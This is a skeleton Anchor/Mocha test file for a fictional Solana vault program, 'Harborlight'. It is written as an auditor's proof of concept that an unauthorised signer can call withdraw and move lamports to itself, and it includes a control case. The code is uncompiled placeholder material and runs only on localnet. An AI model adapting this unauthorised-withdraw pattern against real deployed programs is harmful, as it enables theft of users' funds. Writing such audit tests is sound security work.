/**
 * Fictional Harborlight scaffold: suspected missing authority constraint
 * on a vault withdraw instruction (Anchor).
 *
 * Status: SKELETON ONLY. Not compiled, not run. Harborlight is fictional;
 * the IDL type, instruction name, and account names below are placeholders.
 * Wire them to the audited program's real IDL before drawing conclusions.
 */
import * as anchor from "@coral-xyz/anchor";
import { Program } from "@coral-xyz/anchor";
import { expect } from "chai";
// TODO: import the real generated IDL type, e.g.
// import { Harborlight } from "../target/types/harborlight";

describe("harborlight (fictional) — unauthorized withdraw", () => {
  const provider = anchor.AnchorProvider.env();
  anchor.setProvider(provider);

  // TODO: const program = anchor.workspace.Harborlight as Program<Harborlight>;
  const program = anchor.workspace.Harborlight as Program<any>;

  const authority = anchor.web3.Keypair.generate(); // legitimate vault owner
  const attacker = anchor.web3.Keypair.generate(); // unauthorized signer
  let vaultPda: anchor.web3.PublicKey;

  const VAULT_LAMPORTS = 2_000_000_000; // 2 SOL fixture
  const WITHDRAW_LAMPORTS = 500_000_000; // 0.5 SOL

  before(async () => {
    // Fund both actors on localnet.
    for (const kp of [authority, attacker]) {
      const sig = await provider.connection.requestAirdrop(
        kp.publicKey,
        2 * anchor.web3.LAMPORTS_PER_SOL
      );
      await provider.connection.confirmTransaction(sig);
    }

    [vaultPda] = anchor.web3.PublicKey.findProgramAddressSync(
      [Buffer.from("vault"), authority.publicKey.toBuffer()],
      program.programId
    );

    // Precondition: initialize + fund the vault as the legitimate authority.
    // TODO: match the real initialize instruction / account names.
    await program.methods
      .initializeVault(new anchor.BN(VAULT_LAMPORTS))
      .accounts({ vault: vaultPda, authority: authority.publicKey })
      .signers([authority])
      .rpc();
  });

  it("attacker withdraws lamports without being the authority", async () => {
    const vaultBefore = await provider.connection.getBalance(vaultPda);
    const attackerBefore = await provider.connection.getBalance(attacker.publicKey);

    // Suspected bug: `withdraw` checks the signer exists but never
    // constrains it to vault.authority (missing has_one / constraint).
    await program.methods
      .withdraw(new anchor.BN(WITHDRAW_LAMPORTS))
      .accounts({
        vault: vaultPda,
        destination: attacker.publicKey,
        authority: attacker.publicKey, // <-- not the stored authority
      })
      .signers([attacker])
      .rpc();

    // Impact assertion (lamports): exact vault delta, attacker gains net of fees.
    const vaultAfter = await provider.connection.getBalance(vaultPda);
    const attackerAfter = await provider.connection.getBalance(attacker.publicKey);
    expect(vaultBefore - vaultAfter).to.equal(WITHDRAW_LAMPORTS);
    expect(attackerAfter).to.be.greaterThan(attackerBefore);
  });

  it("control: precondition removed — empty / foreign vault must fail", async () => {
    // Control case: same call shape, but the precondition is removed —
    // a fresh authority with no initialized/funded vault. The call must
    // fail and move 0 lamports. If it succeeds, the test above proves
    // nothing about an authority check.
    const stranger = anchor.web3.Keypair.generate();
    const sig = await provider.connection.requestAirdrop(
      stranger.publicKey,
      anchor.web3.LAMPORTS_PER_SOL
    );
    await provider.connection.confirmTransaction(sig);

    const [emptyVaultPda] = anchor.web3.PublicKey.findProgramAddressSync(
      [Buffer.from("vault"), stranger.publicKey.toBuffer()],
      program.programId
    );
    const before = await provider.connection.getBalance(stranger.publicKey);

    let threw = false;
    try {
      await program.methods
        .withdraw(new anchor.BN(WITHDRAW_LAMPORTS))
        .accounts({
          vault: emptyVaultPda, // never initialized / funded
          destination: attacker.publicKey,
          authority: stranger.publicKey,
        })
        .signers([stranger])
        .rpc();
    } catch {
      threw = true;
    }
    expect(threw, "control call must fail").to.equal(true);

    const after = await provider.connection.getBalance(stranger.publicKey);
    // Only the failed-tx fee may be spent; no withdraw amount moves.
    expect(before - after).to.be.lessThan(WITHDRAW_LAMPORTS);
  });
});
